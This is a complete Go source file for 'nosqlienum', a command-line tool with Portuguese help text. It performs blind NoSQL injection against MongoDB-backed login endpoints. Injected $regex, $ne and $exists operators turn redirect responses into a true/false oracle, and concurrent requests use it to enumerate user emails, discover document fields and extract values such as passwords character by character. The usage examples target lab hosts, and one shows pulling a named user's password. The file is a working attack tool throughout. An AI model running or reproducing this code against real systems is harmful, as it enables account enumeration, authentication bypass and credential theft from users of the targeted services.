package main

import (
	"bytes"
	"context"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
)

const versao = "nosqlienum 1.0"

type config struct {
	alvo      string
	modo      string
	ident     string
	truthy    []string
	target    string
	identVal  string
	wordlist  string
	charset   string
	maxLen    int
	form      bool
	okStatus  map[int]bool
	okRegex   *regexp.Regexp
	failRegex *regexp.Regexp
	conc      int
	timeout   time.Duration
	atraso    time.Duration
	ndjson    bool
	verbose   bool
}

type listaFlag []string

func (l *listaFlag) String() string     { return strings.Join(*l, ",") }
func (l *listaFlag) Set(v string) error { *l = append(*l, v); return nil }

func uso() {
	w := flag.CommandLine.Output()
	fmt.Fprintf(w, "%s — enumeração cega de NoSQL injection por oráculo booleano\n\n", versao)
	fmt.Fprint(w, `Abusa de um endpoint que aceita operadores do MongoDB vindos do usuário
($regex, $ne, $exists) e usa o sucesso/fracasso da resposta como oráculo para
extrair identidades, nomes de campo e valores — em paralelo.

USO
  nosqlienum -u <url> -mode <ids|fields|extract> [opções]

MODOS
  ids      enumera os valores do campo de identidade, prefixo a prefixo
  fields   testa nomes de campo com $exists (precisa de -w)
  extract  extrai o valor de -target, caractere a caractere

OPÇÕES
`)
	flag.PrintDefaults()
	fmt.Fprint(w, `
ORÁCULO
  Sucesso = status na lista de -ok-status (padrão 301,302,303,307,308) e, se
  -ok-regex for dado, o corpo casar com ela. -fail-regex descarta a resposta
  mesmo que o status bata — útil quando o app devolve 302 para o /login também.

EXEMPLOS
  # quais e-mails existem na coleção de usuários
  nosqlienum -u http://alvo-f.lab/auth/login -mode ids -ident email

  # o documento do usuário tem campo "role"? e "token"? e "otp"?
  nosqlienum -u http://alvo-f.lab/auth/login -mode fields \
      -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt

  # extrai a senha de um usuário específico (campo em texto claro)
  nosqlienum -u http://alvo-f.lab/auth/login -mode extract \
      -ident email -ident-value 'anne.carroll@alvo-f.lab' -target password

  # mesma coisa, mas o app lê form-urlencoded em vez de JSON
  nosqlienum -u http://alvo/login -mode ids -form -ident user -truthy pass
`)
}

func morre(formato string, args ...any) {
	fmt.Fprintf(os.Stderr, "nosqlienum: "+formato+"\n", args...)
	fmt.Fprintln(os.Stderr, `tente "nosqlienum -h"`)
	os.Exit(2)
}

func main() {
	cfg := &config{}
	var truthy listaFlag
	var okStatus string

	flag.Usage = uso
	flag.StringVar(&cfg.alvo, "u", "", "URL do endpoint vulnerável (obrigatório)")
	flag.StringVar(&cfg.modo, "mode", "ids", "ids | fields | extract")
	flag.StringVar(&cfg.ident, "ident", "email", "campo de identidade usado para selecionar o documento")
	flag.Var(&truthy, "truthy", "campo que precisa ser neutralizado com {\"$ne\":null}; repetível (padrão: password)")
	flag.StringVar(&cfg.target, "target", "", "campo a extrair (modo extract)")
	flag.StringVar(&cfg.identVal, "ident-value", "", "fixa a identidade (valor literal) em vez de usar a primeira que casar")
	flag.StringVar(&cfg.wordlist, "w", "", "wordlist de nomes de campo (modo fields)")
	flag.StringVar(&cfg.charset, "charset", "abcdefghijklmnopqrstuvwxyz0123456789._@-+", "alfabeto testado por posição")
	flag.IntVar(&cfg.maxLen, "maxlen", 64, "tamanho máximo do valor extraído")
	flag.BoolVar(&cfg.form, "form", false, "envia form-urlencoded (campo[$op]=v) em vez de JSON")
	flag.StringVar(&okStatus, "ok-status", "301,302,303,307,308", "status HTTP que contam como sucesso")
	okRe := flag.String("ok-regex", "", "corpo precisa casar com esta regex para contar como sucesso")
	failRe := flag.String("fail-regex", "", "corpo casando com esta regex nunca é sucesso")
	flag.IntVar(&cfg.conc, "c", 30, "requisições simultâneas")
	flag.DurationVar(&cfg.timeout, "timeout", 15*time.Second, "timeout por requisição")
	flag.DurationVar(&cfg.atraso, "delay", 0, "atraso entre requisições de um mesmo worker")
	flag.BoolVar(&cfg.ndjson, "json", false, "emite eventos NDJSON em stdout (contrato de ../EVENTOS.md)")
	flag.BoolVar(&cfg.verbose, "v", false, "mostra cada tentativa em stderr")
	flag.Parse()

	if cfg.alvo == "" {
		morre("faltou -u <url>")
	}
	if _, err := url.Parse(cfg.alvo); err != nil {
		morre("URL inválida: %v", err)
	}
	cfg.truthy = truthy
	if len(cfg.truthy) == 0 {
		cfg.truthy = []string{"password"}
	}
	cfg.okStatus = map[int]bool{}
	for _, s := range strings.Split(okStatus, ",") {
		if s = strings.TrimSpace(s); s == "" {
			continue
		}
		n, err := strconv.Atoi(s)
		if err != nil {
			morre("-ok-status: %q não é um código HTTP", s)
		}
		cfg.okStatus[n] = true
	}
	var err error
	if *okRe != "" {
		if cfg.okRegex, err = regexp.Compile(*okRe); err != nil {
			morre("-ok-regex: %v", err)
		}
	}
	if *failRe != "" {
		if cfg.failRegex, err = regexp.Compile(*failRe); err != nil {
			morre("-fail-regex: %v", err)
		}
	}
	if cfg.conc < 1 {
		cfg.conc = 1
	}

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	o := novoOraculo(cfg)
	o.evento(map[string]any{"kind": "begin", "tool": "nosqlienum", "v": 1,
		"start": time.Now().UTC().Format(time.RFC3339), "argv": os.Args[1:]})

	switch cfg.modo {
	case "ids":
		modoIds(ctx, o)
	case "fields":
		if cfg.wordlist == "" {
			morre("modo fields precisa de -w <wordlist de nomes de campo>")
		}
		modoFields(ctx, o)
	case "extract":
		if cfg.target == "" {
			morre("modo extract precisa de -target <campo>")
		}
		modoExtract(ctx, o)
	default:
		morre("-mode desconhecido: %q (use ids, fields ou extract)", cfg.modo)
	}

	dur := time.Since(o.inicio)
	respondidas := o.respostasCount()
	fim := map[string]any{"kind": "end", "tool": "nosqlienum",
		"ok": respondidas > 0, "count": o.achadosCount(), "dur_ms": dur.Milliseconds(),
		"requests": o.contador(), "elapsed": dur.String()}
	if respondidas == 0 {
		fim["err"] = "nenhuma requisição obteve resposta"
	}
	o.evento(fim)
	fmt.Fprintf(os.Stderr, "\n[*] %d requisições em %s\n", o.contador(), time.Since(o.inicio).Truncate(time.Millisecond))
}

type oraculo struct {
	cfg    *config
	cli    *http.Client
	inicio time.Time

	mu        sync.Mutex
	reqs      int
	respostas int
	outM      sync.Mutex
	nach      int
}

func novoOraculo(cfg *config) *oraculo {
	tr := &http.Transport{
		Proxy:               http.ProxyFromEnvironment,
		MaxIdleConns:        cfg.conc * 2,
		MaxIdleConnsPerHost: cfg.conc * 2,
		MaxConnsPerHost:     cfg.conc * 2,
		IdleConnTimeout:     60 * time.Second,
	}
	return &oraculo{
		cfg:    cfg,
		inicio: time.Now(),
		cli: &http.Client{
			Transport:     tr,
			Timeout:       cfg.timeout,
			CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
		},
	}
}

func (o *oraculo) contador() int {
	o.mu.Lock()
	defer o.mu.Unlock()
	return o.reqs
}

func (o *oraculo) respostasCount() int {
	o.mu.Lock()
	defer o.mu.Unlock()
	return o.respostas
}

func (o *oraculo) achadosCount() int {
	o.outM.Lock()
	defer o.outM.Unlock()
	return o.nach
}

func (o *oraculo) evento(m map[string]any) {
	if !o.cfg.ndjson {
		return
	}
	b, err := json.Marshal(m)
	if err != nil {
		return
	}
	o.outM.Lock()
	fmt.Println(string(b))
	o.outM.Unlock()
}

func (o *oraculo) achado(m map[string]any) {
	o.outM.Lock()
	defer o.outM.Unlock()
	o.nach++
	if o.cfg.ndjson {
		b, _ := json.Marshal(m)
		fmt.Println(string(b))
		return
	}
	switch m["kind"] {
	case "user":
		fmt.Printf("%s\n", m["value"])
	case "field":
		fmt.Printf("campo: %s\n", m["field"])
	case "credential":
		fmt.Printf("%s:%s\n", m["user"], m["secret"])
	}
}

func (o *oraculo) corpo(cond map[string]map[string]any) (io.Reader, string) {
	if o.cfg.form {
		vals := url.Values{}
		for campo, ops := range cond {
			for op, v := range ops {
				vals.Set(campo+"["+op+"]", fmt.Sprint(v))
			}
		}
		return strings.NewReader(vals.Encode()), "application/x-www-form-urlencoded"
	}
	doc := map[string]any{}
	for campo, ops := range cond {
		inner := map[string]any{}
		for op, v := range ops {
			inner[op] = v
		}
		doc[campo] = inner
	}
	b, _ := json.Marshal(doc)
	return bytes.NewReader(b), "application/json"
}

func (o *oraculo) pergunta(ctx context.Context, cond map[string]map[string]any) bool {
	if o.cfg.atraso > 0 {
		select {
		case <-time.After(o.cfg.atraso):
		case <-ctx.Done():
			return false
		}
	}
	body, ct := o.corpo(cond)
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, o.cfg.alvo, body)
	if err != nil {
		return false
	}
	req.Header.Set("Content-Type", ct)

	resp, err := o.cli.Do(req)
	o.mu.Lock()
	o.reqs++
	if err == nil {
		o.respostas++
	}
	o.mu.Unlock()
	if err != nil {
		return false
	}
	defer resp.Body.Close()

	var corpo []byte
	if o.cfg.okRegex != nil || o.cfg.failRegex != nil {
		corpo, _ = io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	} else {
		io.Copy(io.Discard, io.LimitReader(resp.Body, 1<<20))
	}

	ok := o.cfg.okStatus[resp.StatusCode]
	if o.cfg.okRegex != nil {
		ok = ok && o.cfg.okRegex.Match(corpo)
	}
	if ok && o.cfg.failRegex != nil && o.cfg.failRegex.Match(corpo) {
		ok = false
	}
	if o.cfg.verbose {
		fmt.Fprintf(os.Stderr, "  [%d] %v -> %v\n", resp.StatusCode, cond, ok)
	}
	return ok
}

func (o *oraculo) base() map[string]map[string]any {
	cond := map[string]map[string]any{}
	for _, c := range o.cfg.truthy {
		cond[c] = map[string]any{"$ne": nil}
	}
	return cond
}

func (o *oraculo) identCond(cond map[string]map[string]any, re string) {
	cond[o.cfg.ident] = map[string]any{"$regex": re}
}

func clona(m map[string]map[string]any) map[string]map[string]any {
	n := make(map[string]map[string]any, len(m))
	for k, v := range m {
		i := make(map[string]any, len(v))
		for kk, vv := range v {
			i[kk] = vv
		}
		n[k] = i
	}
	return n
}

func escapa(s string) string { return regexp.QuoteMeta(s) }

func testaAlfabeto(ctx context.Context, o *oraculo, monta func(ch rune) map[string]map[string]any) []rune {
	runes := []rune(o.cfg.charset)
	hits := make([]bool, len(runes))
	sem := make(chan struct{}, o.cfg.conc)
	var wg sync.WaitGroup

	for i, ch := range runes {
		if ctx.Err() != nil {
			break
		}
		wg.Add(1)
		sem <- struct{}{}
		go func(i int, ch rune) {
			defer wg.Done()
			defer func() { <-sem }()
			hits[i] = o.pergunta(ctx, monta(ch))
		}(i, ch)
	}
	wg.Wait()

	var out []rune
	for i, h := range hits {
		if h {
			out = append(out, runes[i])
		}
	}
	return out
}

func modoIds(ctx context.Context, o *oraculo) {
	var achados []string
	visto := map[string]bool{}

	var desce func(prefixo string)
	desce = func(prefixo string) {
		if ctx.Err() != nil || len(prefixo) > o.cfg.maxLen {
			return
		}
		filhos := testaAlfabeto(ctx, o, func(ch rune) map[string]map[string]any {
			cond := o.base()
			o.identCond(cond, "^"+escapa(prefixo+string(ch)))
			return cond
		})
		for _, ch := range filhos {
			cand := prefixo + string(ch)
			condEx := o.base()
			o.identCond(condEx, "^"+escapa(cand)+"$")
			if o.pergunta(ctx, condEx) && !visto[cand] {
				visto[cand] = true
				achados = append(achados, cand)
				o.achado(map[string]any{"kind": "user", "tool": "nosqlienum",
					"field": o.cfg.ident, "value": cand})
			}
			desce(cand)
		}
	}

	fmt.Fprintf(os.Stderr, "[*] enumerando %q por prefixo (alfabeto de %d)\n", o.cfg.ident, len([]rune(o.cfg.charset)))
	desce("")
	fmt.Fprintf(os.Stderr, "[*] %d valor(es) de %s\n", len(achados), o.cfg.ident)
}

func modoFields(ctx context.Context, o *oraculo) {
	f, err := os.Open(o.cfg.wordlist)
	if err != nil {
		morre("wordlist: %v", err)
	}
	defer f.Close()

	var nomes []string
	dec := lerLinhas(f)
	for _, n := range dec {
		if n == "" || strings.HasPrefix(n, "#") {
			continue
		}
		nomes = append(nomes, n)
	}
	fmt.Fprintf(os.Stderr, "[*] testando $exists em %d nome(s) de campo\n", len(nomes))

	hits := make([]bool, len(nomes))
	sem := make(chan struct{}, o.cfg.conc)
	var wg sync.WaitGroup
	for i, nome := range nomes {
		if ctx.Err() != nil {
			break
		}
		wg.Add(1)
		sem <- struct{}{}
		go func(i int, nome string) {
			defer wg.Done()
			defer func() { <-sem }()
			cond := o.base()
			if o.cfg.identVal != "" {
				o.identCond(cond, "^"+escapa(o.cfg.identVal)+"$")
			} else if _, jaTem := cond[o.cfg.ident]; !jaTem {
				cond[o.cfg.ident] = map[string]any{"$ne": nil}
			}
			if _, jaTem := cond[nome]; jaTem {
				return
			}
			cond[nome] = map[string]any{"$exists": true}
			hits[i] = o.pergunta(ctx, cond)
		}(i, nome)
	}
	wg.Wait()

	n := 0
	for i, h := range hits {
		if h {
			n++
			o.achado(map[string]any{"kind": "field", "tool": "nosqlienum", "field": nomes[i]})
		}
	}
	fmt.Fprintf(os.Stderr, "[*] %d campo(s) confirmado(s)\n", n)
}

func modoExtract(ctx context.Context, o *oraculo) {
	quem := o.cfg.identVal
	if quem == "" {
		quem = "(primeiro documento)"
	}
	fmt.Fprintf(os.Stderr, "[*] extraindo %q de %s\n", o.cfg.target, quem)

	monta := func(prefixoRe string) map[string]map[string]any {
		cond := o.base()
		if o.cfg.identVal != "" {
			o.identCond(cond, "^"+escapa(o.cfg.identVal)+"$")
		}
		cond[o.cfg.target] = map[string]any{"$regex": prefixoRe}
		return cond
	}

	if !o.pergunta(ctx, monta(".")) {
		fmt.Fprintf(os.Stderr, "[!] %q não casa nem com a regex \".\" — campo ausente, não-string ou identidade errada\n", o.cfg.target)
		return
	}

	valor := ""
	for len(valor) < o.cfg.maxLen && ctx.Err() == nil {
		hits := testaAlfabeto(ctx, o, func(ch rune) map[string]map[string]any {
			return monta("^" + escapa(valor+string(ch)))
		})
		if len(hits) == 0 {
			break
		}
		if len(hits) > 1 {
			fmt.Fprintf(os.Stderr, "[!] %d caracteres casam na posição %d (%q) — fixe -ident-value\n",
				len(hits), len(valor)+1, string(hits))
		}
		valor += string(hits[0])
		fmt.Fprintf(os.Stderr, "\r[+] %s", valor)
	}
	fmt.Fprintln(os.Stderr)

	if valor != "" {
		o.achado(map[string]any{"kind": "credential", "tool": "nosqlienum",
			"user": o.cfg.identVal, "field": o.cfg.target, "secret": valor})
	}
}

func lerLinhas(r io.Reader) []string {
	b, err := io.ReadAll(r)
	if err != nil {
		morre("lendo wordlist: %v", err)
	}
	linhas := strings.Split(strings.ReplaceAll(string(b), "\r\n", "\n"), "\n")
	out := linhas[:0]
	for _, l := range linhas {
		if l = strings.TrimSpace(l); l != "" {
			out = append(out, l)
		}
	}
	sort.SliceStable(out, func(i, j int) bool { return false })
	return out
}
